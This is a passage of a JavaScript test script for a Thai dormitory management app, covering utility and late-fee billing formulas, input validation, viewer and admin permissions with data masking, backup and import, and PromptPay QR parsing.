  check('ผู้ที่เปิดดูอย่างเดียวดูปฏิทินได้', api('calendar.month', { _key: getSetting_('view_token', ''), ym: thisYm }).ok, true);
  setSetting_('share_link_enabled', 'ปิด');
  const o = global.Session.getActiveUser; global.Session.getActiveUser = () => ({ getEmail: () => '' });
  check('ยังไม่ล็อกอิน ดูปฏิทินไม่ได้', api('calendar.month', { ym: thisYm }).ok, false);
  global.Session.getActiveUser = o;

  [fix.id, lateJob.id].forEach(id => api('repair.delete', { _key: admKey, id: id }));
  api('ac.delete', { _key: admKey, id: acb.id }); api('building.delete', { _key: admKey, id: bld.id });
}

console.log('\n── สูตรค่าน้ำ-ค่าไฟ-ค่าปรับ ──');
check('ตามจริง 8.50 × 11 = 93.50', billUtilityCharge_('คิดตามจริง', {rate:8.5}, 11).satang, 9350);
check('ตามจริง 8.50 × 202 = 1,717', billUtilityCharge_('คิดตามจริง', {rate:8.5}, 202).satang, 171700);
check('เหมาเดือน 100', billUtilityCharge_('เหมาจ่ายรายเดือน', {flat:100}, 0).satang, 10000);
check('เหมาหัว 100 × 2 คน', billUtilityCharge_('เหมาจ่ายรายหัว', {perHead:100}, 0, 2).satang, 20000);
check('ขั้นต่ำเงิน 15/หน่วย ขั้นต่ำ 100: 5 หน่วย', billUtilityCharge_('คิดตามจริง (ขั้นต่ำเป็นจำนวนเงิน)', {rate:15,minAmount:100}, 5).satang, 10000);
check('ขั้นต่ำเงิน: 20 หน่วย = 300', billUtilityCharge_('คิดตามจริง (ขั้นต่ำเป็นจำนวนเงิน)', {rate:15,minAmount:100}, 20).satang, 30000);
check('ขั้นต่ำยูนิต 7 เหมา 100: 5/7/8 หน่วย', [5,7,8].map(u => billUtilityCharge_('คิดตามจริง (ขั้นต่ำเป็นยูนิต)', {rate:15,minUnits:7,minFlat:100}, u).satang), [10000,10000,12000]);
check('บวกส่วนต่าง 5 หน่วยเหมา 150 +25: 4/5/6', [4,5,6].map(u => billUtilityCharge_('คิดตามจริง (บวกส่วนต่างจากราคาขั้นต่ำ)', {rate:25,minUnits:5,minFlat:150}, u).satang), [15000,15000,17500]);
check('ขั้นบันได 1–100@8, 101+@7: 200 หน่วย = 1,500', billUtilityCharge_('คิดตามจริง (แบบขั้นบันได)', {tiers:[{from:1,to:100,rate:8},{from:101,to:null,rate:7}]}, 200).satang, 150000);
check('ขั้นบันได 1–5@25, 6+ เหมา 150: 4/5/6', [4,5,6].map(u => billUtilityCharge_('คิดตามจริง (แบบขั้นบันได)', {tiers:[{from:1,to:5,rate:25},{from:6,to:null,flat:150}]}, u).satang), [10000,12500,27500]);
check('อ้างอิงบิล 11.22 × 34 = 381.48', billUtilityCharge_('อ้างอิงตามใบแจ้งหนี้', {billRate:11.22}, 34).satang, 38148);
check('อ้างอิงบิล ยังไม่มีบิล → ไม่สมบูรณ์', billUtilityCharge_('อ้างอิงตามใบแจ้งหนี้', {billRate:null}, 34).incomplete, true);
check('ข้อความตัวอย่างมียอดบาท', /93\.50/.test(billUtilityCharge_('คิดตามจริง', {rate:8.5}, 11).text), true);
check('ราคาจากบิล 3,589 ÷ 320 ปัดขึ้น = 11.22', billRateFromBills_([{total:3589,units:320}]), 11.22);
check('ราคาจากบิล 454.75 ÷ 27 ปัดขึ้น = 16.85 (Horga โชว์ 16.84)', billRateFromBills_([{total:454.75,units:27}]), 16.85);
check('ราคาจากบิล 2 มิเตอร์ รวมกันก่อนหาร', billRateFromBills_([{total:1000,units:200},{total:500,units:50}]), 6);
check('ดอกเบี้ยผิดนัด 5%/ปี ยอด 5,000 บาท 1 วัน = 0.69', billLateFee_('ดอกเบี้ยผิดนัด', {interest:5}, 500000, 1, 31), 69);
check('ดอกเบี้ยผิดนัด 30 วัน = 20.55', billLateFee_('ดอกเบี้ยผิดนัด', {interest:5}, 500000, 30, 31), 2055);
check('รายวัน 100 ไม่ตั้งเพดาน เดือน 31 วัน ช้า 40 วัน = 3,100', billLateFee_('รายวัน', {daily:100,cap:0}, 500000, 40, 31), 310000);
check('รายวัน 100 เพดาน 500', billLateFee_('รายวัน', {daily:100,cap:500}, 500000, 8, 31), 50000);
check('ขั้นบันได 1–5@20, 6–10@50 ช้า 8 วัน = 250', billLateFee_('ขั้นบันได', {tiers:[{from:1,to:5,daily:20},{from:6,to:10,daily:50}]}, 500000, 8, 31), 25000);
check('ปิดค่าปรับ = 0', billLateFee_('ปิด', {}, 500000, 8, 31), 0);
check('แบ่งรายการย่อย 100+200 กับยอด 450', billSplitParts_([{name:'น้ำ',amount:100,isWater:true},{name:'เน็ต',amount:200}], 45000), [15000,30000]);
check('แบ่งรายการย่อย เศษให้ตัวสุดท้าย', billSplitParts_([{amount:100},{amount:200}], 10001), [3333,6668]);
check('ปัดยอดรวมขึ้นบาทเต็ม 4,063.50 → 4,064', billRoundBill_([260000,26350,120000], 'ปัดยอดรวมขึ้นเป็นบาทเต็ม'), {lines:[260000,26350,120000], total:406400, adjust:50});
check('ไม่ปัด', billRoundBill_([26350], 'ไม่ปัด').total, 26350);
check('ปัดทุกรายการขึ้น', billRoundBill_([26350,9350], 'ปัดทุกรายการขึ้น').lines, [26400,9400]);
check('bahtToSatang_ "2,600"', bahtToSatang_('2,600'), 260000);
check('เศษหน่วย 8.50 × 0.333 ปัดสตางค์ขึ้น = 284', billUtilityCharge_('คิดตามจริง', {rate:8.5}, 0.333).satang, 284);
check('ขั้นบันไดไม่ตกช่อง 100.5 หน่วย = 803.50', billUtilityCharge_('คิดตามจริง (แบบขั้นบันได)', {tiers:[{from:1,to:100,rate:8},{from:101,to:null,rate:7}]}, 100.5).satang, 80350);
check('ขั้นบันไดเหมา 5.5 หน่วย = 125 + 150', billUtilityCharge_('คิดตามจริง (แบบขั้นบันได)', {tiers:[{from:1,to:5,rate:25},{from:6,to:null,flat:150}]}, 5.5).satang, 27500);
check('วิธีคิดที่ไม่รู้จัก → ไม่สมบูรณ์', billUtilityCharge_('xyz', {rate:8}, 5).incomplete, true);
check('แบบค่าปรับที่ไม่รู้จัก → โยนข้อผิดพลาด', (function () { try { billLateFee_('xyz', {}, 100, 1, 30); return false; } catch (e) { return true; } })(), true);
check('แบบปัดเศษที่ไม่รู้จัก → โยนข้อผิดพลาด', (function () { try { billRoundBill_([100], 'xyz'); return false; } catch (e) { return true; } })(), true);

console.log('\n── 20. ตั้งค่าบิล ──');
const noBillSheets = () => !BILL_SHEETS.some(n => !!SpreadsheetApp.getActiveSpreadsheet().getSheetByName(n));
{
  // ฝั่ง Apps Script (onCloudflare_ จริง = false) ต้องปฏิเสธและไม่สร้างตาราง Bill
  const r = api('billset.get', { _key: adminKey });
  check('Apps Script: billset.get ถูกปฏิเสธ', [r.ok, r.error], [false, 'ตั้งค่าหอพักใช้ได้บนระบบหลัก (Cloudflare) เท่านั้น']);
  check('Apps Script: ไม่สร้างตาราง Bill', noBillSheets(), true);
  check('Apps Script: billRoom.save ถูกปฏิเสธ', api('billRoom.save', { _key: adminKey, rooms: ['111'], patch: { rentRoom: 1 } }).ok, false);
  importAll_({ mode: 'merge', data: { sheets: { BillRooms: [{ room: '111', rentRoom: 1 }], BillFiles: [{ id: 'x', mime: 'image/png', data: 'AA==' }] } } });
  check('Apps Script: นำเข้าไฟล์สำรองที่มีตาราง Bill ไม่สร้างตาราง', noBillSheets(), true);
  const csvBill = api('backup.csv', { _key: adminKey, sheet: 'BillAccounts' });
  check('Apps Script: backup.csv ตาราง Bill → ok:false และไม่สร้างตาราง', [csvBill.ok, noBillSheets()], [false, true]);
  const mtr = api('billMeter.get', { _key: adminKey, kind: 'ไฟ', month: '2026-11' });
  check('Apps Script: billMeter.get ถูกปฏิเสธและไม่สร้างตาราง', [mtr.ok, noBillSheets()], [false, true]);
  check('Apps Script: backup.sheets ไม่มีตาราง Bill', api('backup.sheets', { _key: adminKey }).data.some(n => BILL_SHEETS.indexOf(n) >= 0), false);
}

const _cfHost = onCloudflare_;
onCloudflare_ = () => true;
setSetting_('share_link_enabled', 'เปิด');
{
  const bs = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const vs = (action, p) => api(action, Object.assign({ _key: getSetting_('view_token', '') }, p || {}));
  const rowOf = room => readRows_(SHEETS.ROOMS).filter(r => r.room === room)[0];
  const viewOf = room => bs('billset.get').data.rooms.filter(r => r.room === room)[0];
  const tlv = (t, v) => t + String(v.length).padStart(2, '0') + v;

  check('stub Cloudflare: hostSheets_ รวมตาราง Bill', BILL_SHEETS.every(n => hostSheets_().indexOf(n) >= 0), true);

  // ทะเบียนห้อง
  api('room.save', { _key: adminKey, record: { room: '111', status: 'มีผู้เช่า', rent: 3000 } });
  api('room.save', { _key: adminKey, record: { room: '112', status: 'มีผู้เช่า', rent: 3000 } });
  api('room.save', { _key: adminKey, record: { room: '115', status: 'มีผู้เช่า', rent: 3500 } });
  api('room.save', { _key: adminKey, record: { room: '212', status: 'ว่าง', rent: 3500 } });

  // ค่าเช่ารายห้อง
  const r1 = bs('billRoom.save', { rooms: ['111', '112'], patch: { rentRoom: '2,600', rentFurniture: 1200 } });
  check('billRoom.save สำเร็จ', r1.ok, true);
  check('Rooms.rent ของ 111 = 3800', rowOf('111').rent, 3800);
  check('Rooms.rent ของ 112 = 3800', rowOf('112').rent, 3800);
  check('BillRooms มี 2 แถว', readRows_(SHEETS.BILL_ROOMS).length, 2);
  bs('billRoom.save', { rooms: ['111'], patch: { elecMethod: 'คิดตามจริง', elecRate: 6.5 } });
  check('patch ภายหลังไม่ล้างค่าห้อง', viewOf('111').rentRoom, 2600);
  check('patch ภายหลังบันทึกค่าไฟ', [viewOf('111').elecMethod, viewOf('111').elecRate], ['คิดตามจริง', 6.5]);
  check('patch ภายหลังไม่แตะ Rooms.rent', rowOf('111').rent, 3800);
  check('ห้องที่ยังไม่มีแถว hasRow:false', viewOf('115').hasRow, false);
  check('ห้องที่ยังไม่มีแถวใช้ Rooms.rent เป็นค่าห้อง', [viewOf('115').rentRoom, viewOf('115').rentFurniture], [3500, 0]);
  check('ยังไม่แก้ทะเบียน → ไม่ขึ้นป้ายไม่ตรง', viewOf('111').rentMismatch, false);
  api('room.save', { _key: adminKey, record: { room: '111', rent: 4000 } });
  check('แก้ Rooms.rent ตรง ๆ → rentMismatch', [viewOf('111').rentMismatch, viewOf('112').rentMismatch], [true, false]);
  const bad1 = bs('billRoom.save', { rooms: ['111'], patch: { rentRoom: '-5' } });
  const bad2 = bs('billRoom.save', { rooms: ['111'], patch: { elecRate: 'abc' } });
  const bad3 = bs('billRoom.save', { rooms: ['111'], patch: { elecMethod: 'แบบแปลก' } });
  check('rentRoom ติดลบ → ok:false ชื่อช่อง', [bad1.ok, /ค่าห้อง/.test(bad1.error)], [false, true]);
  check('elecRate ไม่ใช่ตัวเลข → ok:false ชื่อช่อง', [bad2.ok, /อัตราค่าไฟ/.test(bad2.error)], [false, true]);
  check('elecMethod แปลก → ok:false ชื่อช่อง', [bad3.ok, /วิธีคิดค่าไฟ/.test(bad3.error)], [false, true]);
  check('ห้องที่ไม่มีในทะเบียน → ok:false', bs('billRoom.save', { rooms: ['999'], patch: { rentRoom: 1 } }).ok, false);
  check('ช่องที่ไม่รู้จัก → ok:false', bs('billRoom.save', { rooms: ['111'], patch: { hack: 1 } }).ok, false);
  check('ขั้นบันไดที่ว่าง → ok:false', bs('billRoom.save', { rooms: ['111'], patch: { elecMethod: 'คิดตามจริง (แบบขั้นบันได)', elecParams: { tiers: [] } } }).ok, false);
  check('ล้มแล้วค่าเดิมไม่เปลี่ยน', viewOf('111').rentRoom, 2600);
  check('ขั้นบันไดที่เว้นช่อง → ok:false', bs('billRoom.save', { rooms: ['111'], patch: { elecParams: { tiers: [{ from: 1, to: 5, rate: 8 }, { from: 7, to: null, rate: 7 }] } } }).ok, false);
  check('ขั้นบันไดที่ซ้อนกัน → ok:false', bs('billRoom.save', { rooms: ['111'], patch: { elecParams: { tiers: [{ from: 1, to: 5, rate: 8 }, { from: 5, to: null, rate: 7 }] } } }).ok, false);
  check('ขั้นบันไดช่วงกลางไม่มี "ถึง" → ok:false', bs('billRoom.save', { rooms: ['111'], patch: { elecParams: { tiers: [{ from: 1, to: null, rate: 8 }, { from: 6, to: null, rate: 7 }] } } }).ok, false);
  check('ขั้นบันไดมีทั้งราคาและยอดเหมา → ok:false', bs('billRoom.save', { rooms: ['111'], patch: { elecParams: { tiers: [{ from: 1, to: null, rate: 8, flat: 5 }] } } }).ok, false);
  check('ขั้นบันไดถูกต้อง → บันทึกได้', bs('billRoom.save', { rooms: ['111'], patch: { elecMethod: 'คิดตามจริง (แบบขั้นบันได)', elecParams: { tiers: [{ from: 1, to: 100, rate: 8 }, { from: 101, to: null, rate: 7 }] } } }).ok, true);

  // สิทธิ์ผู้ดูอย่างเดียว + บัญชีรับเงิน
  check('viewer เรียก billRoom.save ไม่ได้', vs('billRoom.save', { rooms: ['111'], patch: { rentRoom: 1 } }).ok, false);
  check('viewer เรียก billBuilding.save ไม่ได้', vs('billBuilding.save', { values: { bill_due_day: 5 } }).ok, false);
  const acc = bs('billAccount.save', { record: { bank: 'ธนาคารทดสอบ', accountName: 'ทดสอบ', accountNo: '1234566789', promptpayType: 'ไม่มี' } });
  check('billAccount.save สำเร็จ', acc.ok, true);
  const logs = readRows_(SHEETS.LOG);
  check('ActivityLog แถวล่าสุดไม่มีเลขบัญชีเต็ม', JSON.stringify(logs[logs.length - 1]).indexOf('1234566789'), -1);
  check('ActivityLog ไม่มีเลขบัญชีเต็มเลยสักแถว', JSON.stringify(logs).indexOf('1234566789'), -1);
  check('viewer เห็นเลขบัญชี 4 ตัวท้าย', vs('billset.get').data.accounts[0].accountNo, '•••• 6789');
  check('viewer canEdit:false', vs('billset.get').data.canEdit, false);
  check('admin เห็นเลขบัญชีเต็ม', bs('billset.get').data.accounts[0].accountNo, '1234566789');
  check('เลขบัญชีผิดรูปแบบ → ok:false', bs('billAccount.save', { record: { bank: 'ธ', accountName: 'ก', accountNo: 'abc' } }).ok, false);
  check('พร้อมเพย์ผิดรูปแบบ → ok:false', bs('billAccount.save', { record: { bank: 'ธ', accountName: 'ก', promptpayType: 'เบอร์โทร', promptpayId: '12' } }).ok, false);
  bs('billRoom.save', { rooms: ['111'], patch: { accountId: acc.data.id } });
  const delAcc = bs('billAccount.delete', { id: acc.data.id });
  check('ลบบัญชีที่ผูกห้อง → ok:false ระบุห้อง', [delAcc.ok, /111/.test(delAcc.error)], [false, true]);
  check('ผูกบัญชีที่ไม่มีจริง → ok:false', bs('billRoom.save', { rooms: ['111'], patch: { accountId: 'nope' } }).ok, false);
  bs('billRoom.save', { rooms: ['111'], patch: { accountId: '' } });
  check('ปลดผูกแล้วลบบัญชีได้', bs('billAccount.delete', { id: acc.data.id }).ok, true);

  // ค่าบริการ
  const svcA = bs('billService.save', { record: { name: 'ทดสอบลบ', parts: [{ name: 'a', amount: 10 }] } }).data;
  check('billService.save ได้รหัส', !!svcA.id, true);
  check('billRoomService.save นับห้อง', bs('billRoomService.save', { rooms: ['111', '112', '115'], serviceId: svcA.id, amount: 300 }).data.count, 3);
  check('มีแถวห้อง x บริการ 3 แถว', readRows_(SHEETS.BILL_ROOM_SERVICES).filter(r => r.serviceId === svcA.id).length, 3);
  check('billRoomService amount:null = เอาออก', (bs('billRoomService.save', { rooms: ['111', '112'], serviceId: svcA.id, amount: null }), readRows_(SHEETS.BILL_ROOM_SERVICES).filter(r => r.serviceId === svcA.id).map(r => r.room)), ['115']);
  check('billRoomService amount ติดลบ → ok:false', bs('billRoomService.save', { rooms: ['111'], serviceId: svcA.id, amount: -1 }).ok, false);
  check('billService.delete สำเร็จ', bs('billService.delete', { id: svcA.id }).ok, true);
  check('ลบบริการแล้วแถวห้องของบริการนั้นหายหมด', readRows_(SHEETS.BILL_ROOM_SERVICES).filter(r => r.serviceId === svcA.id).length, 0);
  check('parts ไม่ใช่รายการ → ok:false', bs('billService.save', { record: { name: 'x', parts: '{"a":1}' } }).ok, false);

  // รูปภาพ
  const png = 'data:image/png;base64,' + Buffer.from('hello image').toString('base64');
  const f1 = bs('billFile.save', { dataUrl: png });
  check('billFile.save รูป png', [f1.ok, f1.data && f1.data.size], [true, 11]);
  check('billFile.get คืน mime และข้อมูล', bs('billFile.get', { id: f1.data.id }).data, { mime: 'image/png', data: Buffer.from('hello image').toString('base64') });
  check('billFile.save ไฟล์ pdf → ok:false', bs('billFile.save', { dataUrl: 'data:application/pdf;base64,AAAA' }).ok, false);
  check('billFile.save png เกิน 400 KB → ok:false', bs('billFile.save', { dataUrl: 'data:image/png;base64,' + Buffer.alloc(401 * 1024).toString('base64') }).ok, false);
  check('bill_logo อ้างรูปที่ไม่มี → ok:false', bs('billBuilding.save', { values: { bill_logo: 'nope' } }).ok, false);
  check('bill_logo อ้างรูปที่มี → ok', bs('billBuilding.save', { values: { bill_logo: f1.data.id } }).ok, true);

  // ผู้ดูอย่างเดียวต้องไม่เห็นรูป QR บัญชี / เลขผู้เสียภาษีเต็ม
  const qrF = bs('billFile.save', { dataUrl: png }).data;
  const accQ = bs('billAccount.save', { record: { bank: 'ธนาคารคิวอาร์', accountName: 'ก', accountNo: '9876543210', qrImage: qrF.id } }).data;
  bs('billBuilding.save', { values: { bill_tax_id: '1234567890121' } });
  check('viewer ดูรูป QR บัญชีไม่ได้', vs('billFile.get', { id: qrF.id }).ok, false);
  check('viewer ดูโลโก้ได้', vs('billFile.get', { id: f1.data.id }).ok, true);
  check('admin ดูรูป QR บัญชีได้', bs('billFile.get', { id: qrF.id }).ok, true);
  const vAll = vs('billset.get').data;
  check('viewer: qrImage ว่างทุกบัญชี', vAll.accounts.every(x => x.qrImage === ''), true);
  check('viewer: เลขผู้เสียภาษีถูกปิดบัง', vAll.building.bill_tax_id, '•••• 0121');
  check('admin: เห็นรูป QR และเลขผู้เสียภาษีเต็ม', [bs('billset.get').data.accounts.filter(x => x.id === accQ.id)[0].qrImage, bs('billset.get').data.building.bill_tax_id], [qrF.id, '1234567890121']);
  bs('billAccount.delete', { id: accQ.id });

  // ค่าทั้งตึก
  check('ค่าเริ่มต้นจาก DEFAULT_SETTINGS', [bs('billset.get').data.building.bill_due_day, bs('billset.get').data.building.bill_late_mode], ['10', 'ดอกเบี้ยผิดนัด']);
  check('billBuilding.save นับที่เปลี่ยน', bs('billBuilding.save', { values: { bill_due_day: 15, bill_name: 'ชื่อทดสอบ' } }).data, { saved: 2 });
  check('billBuilding.save อ่านกลับ', [bs('billset.get').data.building.bill_due_day, bs('billset.get').data.building.bill_name], ['15', 'ชื่อทดสอบ']);
  check('วันที่ 40 → ok:false', bs('billBuilding.save', { values: { bill_issue_day: 40 } }).ok, false);
  check('ดอกเบี้ย 16 → ok:false', bs('billBuilding.save', { values: { bill_late_interest: 16 } }).ok, false);
  check('แบบค่าปรับแปลก → ok:false', bs('billBuilding.save', { values: { bill_late_mode: 'xyz' } }).ok, false);
  check('คีย์ที่ไม่ใช่ bill_ → ok:false', bs('billBuilding.save', { values: { admin_token: 'x' } }).ok, false);
  check('ขั้นบันไดค่าปรับที่เว้นช่อง → ok:false', bs('billBuilding.save', { values: { bill_late_tiers: JSON.stringify([{ from: 1, to: 5, daily: 20 }, { from: 7, to: 10, daily: 50 }]) } }).ok, false);
  check('ขั้นบันไดค่าปรับถูกต้อง → ok', bs('billBuilding.save', { values: { bill_late_tiers: JSON.stringify([{ from: 1, to: 5, daily: 20 }, { from: 6, to: null, flat: 250 }]) } }).ok, true);

  // บิลการไฟฟ้า-ประปา และเทียบค่าน้ำ
  check('เดือนผิดรูปแบบ → ok:false', bs('billUtility.save', { record: { month: '2026-13', kind: 'น้ำ', total: 100, units: 5 } }).ok, false);
  check('หน่วย 0 → ok:false', bs('billUtility.save', { record: { month: '2026-11', kind: 'น้ำ', total: 100, units: 0 } }).ok, false);
  bs('billRoom.save', { rooms: ['115', '212'], patch: { waterMethod: 'เหมาจ่ายรายเดือน', waterParams: { flat: 100 } } });
  const svcW = bs('billService.save', { record: { name: 'ส่วนกลางทดสอบ', parts: [{ name: 'น้ำ', amount: 100, isWater: true }, { name: 'เน็ต', amount: 200 }] } }).data;
  bs('billRoomService.save', { rooms: ['111', '112', '115'], serviceId: svcW.id, amount: 300 });
  bs('billRoomService.save', { rooms: ['212'], serviceId: svcW.id, amount: 300 });
  const occRooms = readRows_(SHEETS.ROOMS).filter(r => r.status === 'มีผู้เช่า').map(r => String(r.room));
  bs('billRoom.save', { rooms: occRooms.filter(r => r !== '115'), patch: { waterMethod: 'ไม่เก็บ', waterRate: '', waterParams: '{}' } });
  const noBill = bs('billWater.check', { month: '2026-11' }).data;
  check('เทียบค่าน้ำ ยังไม่มีบิล → billSatang null', [noBill.billSatang, noBill.over], [null, false]);
  const ub = bs('billUtility.save', { record: { month: '2026-11', kind: 'น้ำ', total: 350, units: 20, meter: 'M1' } });
  check('billUtility.save สำเร็จ', ub.ok, true);
  bs('billUtility.save', { record: { month: '2026-11', kind: 'ไฟ', total: 5000, units: 500 } });
  check('เทียบค่าน้ำ: 400 บาท เทียบบิล 350', bs('billWater.check', { month: '2026-11' }).data, { expectedSatang: 40000, billSatang: 35000, notCounted: 0, missingRooms: [], over: true });
  bs('billUtility.save', { record: { month: '2026-11', kind: 'น้ำ', total: 100, units: 5 } });
  check('เทียบค่าน้ำ บิลหลายใบรวมกัน (350+100 ≥ 400)', bs('billWater.check', { month: '2026-11' }).data.over, false);
  bs('billRoom.save', { rooms: ['112'], patch: { waterMethod: 'คิดตามจริง', waterRate: 15 } });
  check('ห้องที่คิดน้ำตามหน่วยอยู่ใน notCounted', bs('billWater.check', { month: '2026-11' }).data.notCounted, 1);
  check('ห้องที่คิดน้ำตามหน่วยอยู่ใน missingRooms', bs('billWater.check', { month: '2026-11' }).data.missingRooms, ['112']);
  // เหมาจ่ายรายหัวที่ยังไม่ใส่จำนวนคน = ยังไม่รวม (ไม่นับ 0 เงียบ ๆ)
  bs('billRoom.save', { rooms: ['114'], patch: { waterMethod: 'เหมาจ่ายรายหัว', waterParams: { perHead: 100 } } });
  const wHead0 = bs('billWater.check', { month: '2026-11' }).data;
  check('รายหัวไม่มีจำนวนคน → อยู่ใน missingRooms ยอดไม่เพิ่ม', [wHead0.missingRooms, wHead0.expectedSatang], [['112', '114'], 40000]);
  bs('billRoom.save', { rooms: ['114'], patch: { persons: 3 } });
  const wHead3 = bs('billWater.check', { month: '2026-11' }).data;
  check('รายหัวใส่ 3 คน → นับ 300 บาท ไม่อยู่ใน missingRooms', [wHead3.missingRooms, wHead3.expectedSatang, wHead3.notCounted], [['112'], 70000, 1]);
  // ห้องมีผู้เช่าที่ไม่มีแถว/ไม่มีวิธีคิดน้ำ ต้องขึ้นรายชื่อ ไม่ข้ามเงียบ
  deleteRow_(SHEETS.BILL_ROOMS, findRow_(SHEETS.BILL_ROOMS, '311', 'room')._row);
  check('ห้องมีผู้เช่าไม่มีวิธีคิดน้ำ → อยู่ใน missingRooms', bs('billWater.check', { month: '2026-11' }).data.missingRooms, ['112', '311']);
  // ส่วนลดที่มีรายการน้ำ ไม่นับเป็นค่าน้ำที่จะเก็บ (ใช้ตัวเลือกจาก schema)
  const discK = SCHEMA[SHEETS.BILL_SERVICES].filter(c => c.key === 'kind')[0].options.slice(-1)[0];
  const svcD = bs('billService.save', { record: { name: 'ส่วนลดน้ำทดสอบ', kind: discK, parts: [{ name: 'น้ำ', amount: 50, isWater: true }] } });
  bs('billRoomService.save', { rooms: ['115'], serviceId: svcD.data.id, amount: 50 });
  check('บริการประเภทส่วนลดไม่ถูกนับเป็นค่าน้ำ', bs('billWater.check', { month: '2026-11' }).data.expectedSatang, 70000);
  bs('billService.delete', { id: svcD.data.id });
  check('billWater.check เดือนผิดรูปแบบ → ok:false', bs('billWater.check', { month: 'x' }).ok, false);
  check('billUtility.delete สำเร็จ', bs('billUtility.delete', { id: ub.data.id }).ok, true);
  check('billset.get รวมบิลการไฟฟ้า-ประปา', bs('billset.get').data.utilities.length, 2);

  // F2/F6/F7: ตัวเลข — ทศนิยมเกิน 2 ตำแหน่ง · Infinity · ค่าว่างของค่าเช่า
  const rate505 = bs('billRoom.save', { rooms: ['115'], patch: { elecMethod: 'คิดตามจริง', elecRate: '6.505' } });
  check('ราคาต่อหน่วยทศนิยม 3 ตำแหน่ง → ok:false บอกชื่อช่องและเรื่องทศนิยม', [rate505.ok, /ทศนิยม/.test(rate505.error)], [false, true]);
  check('ราคาต่อหน่วย 6.50 → ok', bs('billRoom.save', { rooms: ['115'], patch: { elecMethod: 'คิดตามจริง', elecRate: '6.50' } }).ok, true);
  check('ราคาต่อหน่วย 4.4217 → ok:false', bs('billRoom.save', { rooms: ['115'], patch: { elecRate: 4.4217 } }).ok, false);
  check('ยอดเหมาใน params ทศนิยม 3 ตำแหน่ง → ok:false', bs('billRoom.save', { rooms: ['115'], patch: { waterParams: { flat: 100.005 } } }).ok, false);
  check('ขั้นบันไดราคา 6.501 → ok:false', bs('billRoom.save', { rooms: ['115'], patch: { elecMethod: 'คิดตามจริง (แบบขั้นบันได)', elecParams: { tiers: [{ from: 1, to: null, rate: 6.501 }] } } }).ok, false);
  check('ค่าปรับรายวัน 20.005 → ok:false', bs('billBuilding.save', { values: { bill_late_daily: '20.005' } }).ok, false);
  check('ค่าปรับรายวัน 20.5 → ok', bs('billBuilding.save', { values: { bill_late_daily: '20.5' } }).ok, true);
  bs('billBuilding.save', { values: { bill_late_daily: '0' } });
  ['Infinity', '1e400', '-Infinity'].forEach(function (x) {
    check('ราคา "' + x + '" → ok:false', bs('billRoom.save', { rooms: ['115'], patch: { elecRate: x } }).ok, false);
  });
  check('ค่าเช่า Infinity → ok:false', bs('billRoom.save', { rooms: ['115'], patch: { rentRoom: 'Infinity' } }).ok, false);
  check('ค่าปรับ Infinity → ok:false', bs('billBuilding.save', { values: { bill_late_cap: 'Infinity' } }).ok, false);
  const rent115 = findRow_(SHEETS.ROOMS, '115', 'room').rent;
  check('ค่าห้องเป็นค่าว่าง → ok:false', [bs('billRoom.save', { rooms: ['115'], patch: { rentRoom: '' } }).ok, bs('billRoom.save', { rooms: ['115'], patch: { rentFurniture: null } }).ok], [false, false]);
  check('ค่าห้องว่างไม่แตะค่าเช่าในทะเบียนห้อง', findRow_(SHEETS.ROOMS, '115', 'room').rent, rent115);

  // F5: ค่าปรับรายวันไม่มีเพดานต้องรู้จำนวนวันในเดือน
  check('รายวันไม่ตั้งเพดานและไม่มีจำนวนวันในเดือน → โยนข้อผิดพลาด', (function () { try { billLateFee_('รายวัน', { daily: 100, cap: 0 }, 500000, 5); return false; } catch (e) { return /จำนวนวัน/.test(e.message); } })(), true);
  check('รายวันตั้งเพดานแล้วไม่ต้องใช้จำนวนวันในเดือน', billLateFee_('รายวัน', { daily: 100, cap: 500 }, 500000, 5), 50000);

  // F8: แถวตั้งค่าใหม่ใช้ชื่อไทยและหมายเหตุจาก DEFAULT_SETTINGS
  const capRow = findRow_(SHEETS.SETTINGS, 'bill_late_cap', 'key');
  deleteRow_(SHEETS.SETTINGS, capRow._row);
  bs('billBuilding.save', { values: { bill_late_cap: '123' } });
  const capNew = findRow_(SHEETS.SETTINGS, 'bill_late_cap', 'key');
  check('แถวตั้งค่าที่สร้างใหม่ใช้ชื่อไทย', [capNew.label, capNew.value], ['เพดานค่าปรับ (บาท)', '123']);
  check('หมายเหตุเพดานค่าปรับตรงกับพฤติกรรม (วันในเดือน × ค่าปรับรายวัน)', /วันในเดือน/.test(capNew.note), true);
  bs('billBuilding.save', { values: { bill_late_cap: '0' } });

  // F3: สำรอง CSV — ไม่ส่งออกตารางรูป · F4: รวมไฟล์สำรองต้องไม่ข้าม BillRooms
  check('backup.sheets ไม่มี BillFiles แต่มี BillRooms', [bs('backup.sheets').data.indexOf('BillFiles'), bs('backup.sheets').data.indexOf('BillRooms') >= 0], [-1, true]);
  check('backup.csv BillFiles → ok:false', bs('backup.csv', { sheet: 'BillFiles' }).ok, false);
  check('backup.csv BillRooms → ok', bs('backup.csv', { sheet: 'BillRooms' }).ok, true);
  const r214 = findRow_(SHEETS.BILL_ROOMS, '214', 'room');
  if (r214) deleteRow_(SHEETS.BILL_ROOMS, r214._row);
  const before115 = findRow_(SHEETS.BILL_ROOMS, '115', 'room').rentRoom;
  importAll_({ mode: 'merge', data: { sheets: { BillRooms: [{ room: '115', rentRoom: 77777 }, { room: '214', rentRoom: 1234, rentFurniture: 0 }] } } });
  check('รวมไฟล์สำรอง: BillRooms ห้องใหม่ 214 เข้า', (findRow_(SHEETS.BILL_ROOMS, '214', 'room') || {}).rentRoom, 1234);
  check('รวมไฟล์สำรอง: BillRooms ห้องเดิมไม่ถูกทับ/ซ้ำ', [findRow_(SHEETS.BILL_ROOMS, '115', 'room').rentRoom, readRows_(SHEETS.BILL_ROOMS).filter(x => String(x.room) === '115').length], [before115, 1]);

  // อ่านชนิด QR
  const ppPayload = tlv('00', '01') + tlv('01', '11') + tlv('29', tlv('00', 'A000000677010111') + tlv('01', '0066812345678')) + tlv('53', '764') + tlv('58', 'TH') + tlv('63', 'ABCD');
  check('QR พร้อมเพย์เบอร์โทร', bs('billQr.kind', { payload: ppPayload }).data, { kind: 'พร้อมเพย์ธรรมดา', promptpayType: 'เบอร์โทร', promptpayId: '0812345678' });
  const shopPayload = tlv('00', '01') + tlv('30', tlv('00', 'A000000677010112') + tlv('01', '012345678901234')) + tlv('58', 'TH') + tlv('63', 'ABCD');
  check('QR ร้านค้า (tag 30)', bs('billQr.kind', { payload: shopPayload }).data.kind, 'QR ร้านค้า');
  const otherAid = tlv('00', '01') + tlv('29', tlv('00', 'A000000000000000') + tlv('01', '1')) + tlv('63', 'ABCD');
